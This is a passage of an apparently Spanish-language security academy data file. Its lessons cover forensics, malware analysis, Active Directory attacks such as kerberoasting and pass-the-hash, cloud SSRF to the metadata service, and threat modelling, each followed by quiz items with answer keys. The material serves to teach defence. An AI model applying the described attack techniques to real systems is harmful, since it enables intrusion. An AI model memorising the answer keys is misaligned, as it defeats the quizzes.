   - **severidad** (crítica, alta, media, baja, informativa),
   - descripción e **impacto** en el negocio,
   - **evidencia** reproducible (pedidos, capturas, pasos),
   - **recomendación** concreta,
   - referencias (CWE, OWASP, CVE).
4. Anexos.

**CVSS** (Common Vulnerability Scoring System) da un puntaje de 0 a 10 según cómo se explota (por red o local, complejidad, privilegios necesarios, si requiere que el usuario haga algo) y su impacto en confidencialidad, integridad y disponibilidad. La versión 4.0 se publicó en 2023; la 3.1 sigue siendo muy usada. Rangos: 0.1–3.9 baja, 4–6.9 media, 7–8.9 alta, 9–10 crítica.

Pero el CVSS mide la falla en abstracto: un IDOR "medio" que expone historias clínicas puede ser lo más crítico del informe. El **contexto del negocio** manda.

> Escribí para dos lectores: el gerente que decide el presupuesto y el desarrollador que tiene que arreglarlo.`,
      key: ["resumen ejecutivo + hallazgos reproducibles", "cvss 0–10 · 9+ crítica", "el contexto del negocio manda"],
      quiz: [
        { q: "¿qué debe tener cada hallazgo en un informe?", o: ["solo la captura", "severidad, impacto, evidencia reproducible y recomendación", "el nombre del pentester", "el código del exploit completo"], a: 1, e: "sin evidencia no se puede verificar; sin recomendación no se puede arreglar." },
        { q: "un CVSS de 9.8 se considera…", o: ["bajo", "medio", "alto", "crítico"], a: 3, e: "9.0 a 10.0 es crítico." },
        { q: "¿para quién se escribe el resumen ejecutivo?", o: ["para otros hackers", "para quien decide en el negocio, sin tecnicismos", "para el juez", "para nadie"], a: 1, e: "tiene que permitir decidir prioridades y presupuesto en un minuto de lectura." },
        { q: "una falla con CVSS medio expone datos de salud de pacientes. ¿cómo la priorizás?", o: ["como media, el número manda", "como crítica para este cliente: el impacto en el negocio pesa más", "la ignorás", "como informativa"], a: 1, e: "el CVSS base no conoce el contexto. el informe debe ajustarlo y explicarlo." },
      ],
    },
  ],
});

AcademyData.push({
  id: "m7", tier: 2, ord: 2, n: "07", t: "avanzado", kana: "上級", ic: "flask",
  d: "forense, malware, active directory, nube y modelado de amenazas",
  lessons: [
    {
      id: "a1", t: "forense digital", min: 9, lab: "forense",
      body: `La **forense digital** reconstruye qué pasó en un equipo de forma que pueda sostenerse (ante la empresa, un seguro o un juez).

Principios:
- **No modificar la evidencia**: se trabaja sobre una **copia bit a bit** (imagen), nunca sobre el original.
- **Hash** de la evidencia al adquirirla (sha256). Si después el hash cambia, la evidencia no sirve.
- **Cadena de custodia**: registro de quién tuvo la evidencia, cuándo y qué hizo.
- **Orden de volatilidad** (RFC 3227): primero lo que se pierde más rápido. Registros y caché → **memoria RAM** → conexiones y procesos → disco → logs remotos → backups.

La memoria RAM guarda lo que el disco no: procesos ocultos, conexiones, claves, comandos. Se analiza con herramientas como **Volatility**.

Artefactos útiles en Windows:
- **Registro**: Run keys (inicio automático), UserAssist y ShimCache (programas ejecutados), USBSTOR (pendrives conectados).
- **Prefetch**: qué programas se ejecutaron y cuándo.
- **Eventos**: 4624, 4688, 7045 (servicio instalado).
- **$MFT** del disco NTFS: fechas de creación y modificación de todos los archivos.

En linux: auth.log, el historial de bash, crontabs, /tmp, archivos modificados recientemente.

El producto final es una **línea de tiempo**: a las 03:14 empezó la fuerza bruta, a las 03:20 entró, a las 03:22 creó un usuario, a las 03:25 descargó un archivo, a las 03:40 sacó datos.

> Las marcas de tiempo se pueden falsificar (timestomping). Por eso se cruzan varias fuentes.`,
      key: ["trabajar sobre copia + hash", "cadena de custodia", "ram antes que disco · línea de tiempo"],
      quiz: [
        { q: "¿por qué se calcula el hash de una imagen forense?", o: ["para comprimirla", "para probar que la evidencia no se alteró", "para cifrarla", "por costumbre"], a: 1, e: "el mismo hash al final demuestra integridad desde la adquisición." },
        { q: "según el orden de volatilidad, ¿qué se adquiere antes?", o: ["el disco", "la memoria RAM", "los backups", "los logs del SIEM"], a: 1, e: "la RAM se pierde al apagar; el disco no." },
        { q: "¿qué registra la cadena de custodia?", o: ["los virus", "quién tuvo la evidencia, cuándo y qué hizo con ella", "las contraseñas", "la red"], a: 1, e: "sin ella, la otra parte puede argumentar que la evidencia fue manipulada." },
        { q: "¿qué artefacto de Windows muestra qué pendrives se conectaron?", o: ["prefetch", "la clave USBSTOR del registro", "el $Recycle.Bin", "el archivo hosts"], a: 1, e: "USBSTOR guarda fabricante, modelo y número de serie de los dispositivos USB de almacenamiento." },
      ],
    },
    {
      id: "a2", t: "análisis de malware", min: 9, lab: "malware",
      body: `Analizar malware es entender **qué hace** una muestra para detectarla, bloquearla y saber qué daño hizo.

> Regla número uno: **nunca** en tu PC. Se usa una máquina virtual aislada, sin carpetas compartidas, sin red (o con una red simulada como INetSim), y con instantáneas para volver atrás.

**Análisis estático** (sin ejecutar):
- **Hash** (sha256) y buscarlo en VirusTotal o MalwareBazaar.
- **strings**: dominios, IPs, rutas, mensajes, comandos. Muchas veces el servidor de control (C2) aparece en texto plano.
- **Tipo y estructura**: file, cabecera PE en Windows, **imports** (funciones que usa: CreateRemoteThread, VirtualAllocEx = inyección en otro proceso; InternetOpen = red; CryptEncrypt = cifrado).
- **Empaquetado** (UPX y otros): si casi no hay strings y la entropía es alta, está comprimido u ofuscado.

**Análisis dinámico** (ejecutándolo en el sandbox):
- Qué procesos crea, qué archivos y claves de registro toca, qué persistencia instala.
- Con qué dominios e IPs habla (capturando el tráfico).
- Sandboxes automáticos: ANY.RUN, Hybrid Analysis, CAPE.

**Ingeniería inversa** (avanzado): desensamblar con **Ghidra** o IDA para entender la lógica exacta, sacar la configuración cifrada o escribir un descifrador.

El resultado práctico son **IoC** (hashes, dominios, IPs, claves de registro) y **reglas YARA** para encontrar la misma familia en otros equipos.`,
      key: ["nunca en tu pc: vm aislada", "estático: hash, strings, imports", "dinámico: procesos, registro, red → ioc"],
      quiz: [
        { q: "¿dónde se analiza una muestra de malware?", o: ["en tu notebook con el antivirus apagado", "en una máquina virtual aislada, sin red real y con instantáneas", "en el servidor de la empresa", "en el celular"], a: 1, e: "si se escapa, que no tenga a qué llegar." },
        { q: "corrés strings sobre una muestra y casi no sale texto legible. ¿qué sospechás?", o: ["que es un archivo vacío", "que está empaquetado u ofuscado", "que es inofensivo", "que es una imagen"], a: 1, e: "los packers comprimen o cifran el código; se desempaca en memoria al ejecutarse." },
        { q: "un ejecutable importa VirtualAllocEx, WriteProcessMemory y CreateRemoteThread. ¿qué sugiere?", o: ["que imprime documentos", "inyección de código en otro proceso", "que es un juego", "que actualiza windows"], a: 1, e: "es la combinación clásica para escribir y ejecutar código dentro de otro proceso." },
        { q: "¿qué es Ghidra?", o: ["un antivirus", "una herramienta de ingeniería inversa (desensamblador/decompilador)", "un sandbox online", "un firewall"], a: 1, e: "la publicó la NSA como código abierto; es de las más usadas junto con IDA." },
      ],
    },
    {
      id: "a3", t: "active directory", min: 9,
      body: `En casi todas las empresas con Windows, **Active Directory** (AD) es el corazón: usuarios, equipos, grupos y permisos de toda la red. Comprometer AD es comprometer la empresa.

Piezas:
- **Dominio** (empresa.local) y **controladores de dominio** (DC): los servidores que guardan la base y autentican.
- **Kerberos**: el protocolo de autenticación. Al iniciar sesión obtenés un **TGT** (ticket para pedir tickets); con él pedís **tickets de servicio** (TGS) para cada servidor. **NTLM** es el protocolo viejo que sigue habilitado en muchos lugares.
- **GPO**: políticas que se aplican a miles de equipos a la vez.
- Grupos críticos: **Domain Admins**, **Enterprise Admins**.

Ataques comunes (para entender qué defender):
- **Password spraying**: una contraseña común contra todos los usuarios.
- **Kerberoasting**: cualquier usuario del dominio puede pedir tickets de servicio; parte del ticket está cifrado con la contraseña de la **cuenta de servicio**, que se puede romper fuera de línea si es débil.
- **Pass-the-hash**: con NTLM, el hash de la contraseña sirve para autenticarse sin conocerla.
- **Movimiento lateral** con credenciales de administrador local repetidas en todos los equipos.
- Herramientas como BloodHound grafican los caminos de permisos hasta Domain Admins.

Defensas:
- Contraseñas largas (25+) o **gMSA** (cuentas de servicio administradas) para cuentas de servicio.
- **LAPS**: contraseña de admin local distinta en cada equipo.
- **Modelo por niveles** (tiering): los admins del dominio no inician sesión en PCs comunes.
- Reducir NTLM, MFA, grupo Protected Users, monitorear pedidos de tickets anómalos.`,
      key: ["dc = corazón · tgt → tgs", "kerberoasting: cuentas de servicio débiles", "laps · gmsa · tiering"],
      quiz: [
        { q: "¿qué hace un controlador de dominio?", o: ["sirve páginas web", "guarda la base de AD y autentica a usuarios y equipos", "solo imprime", "es un firewall"], a: 1, e: "por eso es el objetivo final de casi todo ataque interno." },
        { q: "kerberoasting apunta a…", o: ["la impresora", "contraseñas débiles de cuentas de servicio, rompiendo tickets fuera de línea", "el wifi", "el DNS"], a: 1, e: "el ticket de servicio está cifrado con la contraseña de esa cuenta; si es débil, se adivina sin tocar el DC." },
        { q: "¿qué resuelve LAPS?", o: ["que todos los equipos compartan la misma clave de admin local", "da una contraseña de admin local única y rotada en cada equipo", "cifra el disco", "bloquea USB"], a: 1, e: "con la misma clave en todos, comprometer uno es comprometer todos (movimiento lateral)." },
        { q: "un Domain Admin inicia sesión en la PC de recepción para arreglar la impresora. ¿qué riesgo hay?", o: ["ninguno", "si esa PC está comprometida, se pueden robar sus credenciales de dominio", "se borra la impresora", "baja la velocidad"], a: 1, e: "es lo que evita el modelo por niveles: credenciales privilegiadas solo en equipos de su nivel." },
      ],
    },
    {
      id: "a4", t: "nube y contenedores", min: 8,
      body: `En la nube (AWS, Azure, Google Cloud, Vercel, Supabase…) cambian los riesgos: menos servidores que parchear, más **configuración** y más **identidades**.

**Modelo de responsabilidad compartida**: el proveedor protege la infraestructura (centros de datos, hipervisores); **vos** sos responsable de cómo configurás: quién accede, qué es público, tus datos, tu código. Casi todos los incidentes de nube son del lado del cliente.

Errores clásicos:
- **Almacenamiento público** (buckets S3, blobs) con backups o documentos.
- **Claves de acceso** en el código, en un repo de GitHub o en el frontend. Bots escanean GitHub buscándolas en minutos.
- **IAM demasiado amplio**: una función que solo lee una tabla con permisos de administrador.
- Bases de datos con acceso público y contraseña débil. En Supabase: tablas sin **Row Level Security** consultables con la clave pública "anon".
- **SSRF hacia el servicio de metadatos** (169.254.169.254): si la app hace pedidos a URLs que da el usuario, se le puede pedir que lea las credenciales temporales de la instancia. AWS lo mitiga con IMDSv2.

**Contenedores** (Docker, Kubernetes):
- Imágenes con vulnerabilidades o de origen dudoso: escanearlas.
- No correr como root dentro del contenedor; nunca --privileged sin necesidad.
- Montar el socket de Docker dentro de un contenedor equivale a dar root en el host.
- Secretos en variables de entorno o gestores de secretos, no en la imagen.

Buenas prácticas: MFA en todas las cuentas, mínimo privilegio, registros de auditoría (CloudTrail y equivalentes) activos y alertas de gasto (un pico raro suele ser minería con credenciales robadas).`,
      key: ["el proveedor protege la nube · vos lo que ponés en ella", "buckets públicos y claves en el código", "supabase: rls siempre"],
      quiz: [
        { q: "en el modelo de responsabilidad compartida, ¿de quién es la culpa de un bucket público con datos de clientes?", o: ["del proveedor de nube", "del cliente que lo configuró", "de nadie", "del navegador"], a: 1, e: "el proveedor da las herramientas; la configuración es responsabilidad del cliente." },
        { q: "subiste por error una clave de AWS a un repo público y la borraste en el siguiente commit. ¿alcanza?", o: ["sí", "no: queda en el historial y bots la copian en minutos; hay que revocarla", "solo si el repo es chico", "sí, si cambiás el nombre del repo"], a: 1, e: "lo que se publicó una vez se considera comprometido. se revoca y se rota." },
        { q: "en Supabase, ¿qué pasa si una tabla no tiene Row Level Security?", o: ["nada", "cualquiera con la clave pública anon puede leer o escribir según los permisos", "la tabla se borra", "se vuelve más rápida"], a: 1, e: "la clave anon va en el frontend: sin RLS, la base queda abierta." },
        { q: "¿por qué es peligroso montar /var/run/docker.sock dentro de un contenedor?", o: ["consume memoria", "da control total de docker y, en la práctica, root en el host", "rompe la red", "no es peligroso"], a: 1, e: "desde ahí se puede lanzar un contenedor privilegiado que monte el disco del host." },
      ],
    },
    {
      id: "a5", t: "modelado de amenazas y cómo seguir", min: 7,
      body: `El **modelado de amenazas** es pensar los ataques **antes** de construir: más barato que encontrarlos en producción. Cuatro preguntas (Adam Shostack):
1. ¿Qué estamos construyendo? (un diagrama: usuarios, servidores, datos, fronteras de confianza)
2. ¿Qué puede salir mal?
3. ¿Qué vamos a hacer al respecto?
4. ¿Lo hicimos bien?

Para la pregunta 2, **STRIDE** da categorías:
- **S**poofing (suplantar identidad) → autenticación.
- **T**ampering (alterar datos) → integridad.
- **R**epudiation (negar haber hecho algo) → registros.
- **I**nformation disclosure (filtrar información) → confidencialidad.
- **D**enial of service → disponibilidad.
- **E**levation of privilege → autorización.

Aplicalo a tus propios sistemas (VESA, la plataforma de turismo, el sistema de leads): ¿quién puede hacerse pasar por un cliente? ¿qué pasa si alguien cambia un precio? ¿quedaría registro?

**Cómo seguir después de esta academia**:
- Práctica: TryHackMe (rutas guiadas), Hack The Box, PortSwigger Web Security Academy (web, gratis), OverTheWire (linux), CTFs.
- Certificaciones con buena reputación según el camino: **CompTIA Security+** (base general), **eJPT** (pentest inicial, práctica), **OSCP** (pentest, examen práctico exigente), **BTL1** (blue team), y en nube las de cada proveedor.
- Leer informes de incidentes reales y avisos de CISA y del CERT.ar.

> La seguridad se aprende haciendo: cada sistema que construís es un laboratorio. Atacalo vos antes que otro.`,
      key: ["qué construimos · qué puede fallar · qué hacemos · ¿funcionó?", "stride: s t r i d e", "practicar en plataformas legales"],
      quiz: [
        { q: "en STRIDE, la 'R' de repudiation se mitiga principalmente con…", o: ["cifrado", "registros confiables de quién hizo qué", "más ancho de banda", "captchas"], a: 1, e: "si no hay registro, un usuario puede negar haber hecho una acción y no hay forma de probarlo." },
        { q: "¿cuándo conviene hacer el modelado de amenazas?", o: ["después de un incidente", "en el diseño, antes de construir (y al cambiar la arquitectura)", "nunca", "solo en bancos"], a: 1, e: "corregir un diseño cuesta mucho menos que corregir un sistema en producción." },
        { q: "alguien cambia el precio de un producto mandando un campo modificado. en STRIDE es…", o: ["spoofing", "tampering", "denial of service", "repudiation"], a: 1, e: "es alteración de datos (integridad)." },
        { q: "¿qué certificación es conocida por su examen práctico exigente de pentest?", o: ["CompTIA A+", "OSCP", "ITIL", "PMP"], a: 1, e: "OSCP exige comprometer máquinas en un examen práctico de muchas horas." },
      ],
    },
  ],
});
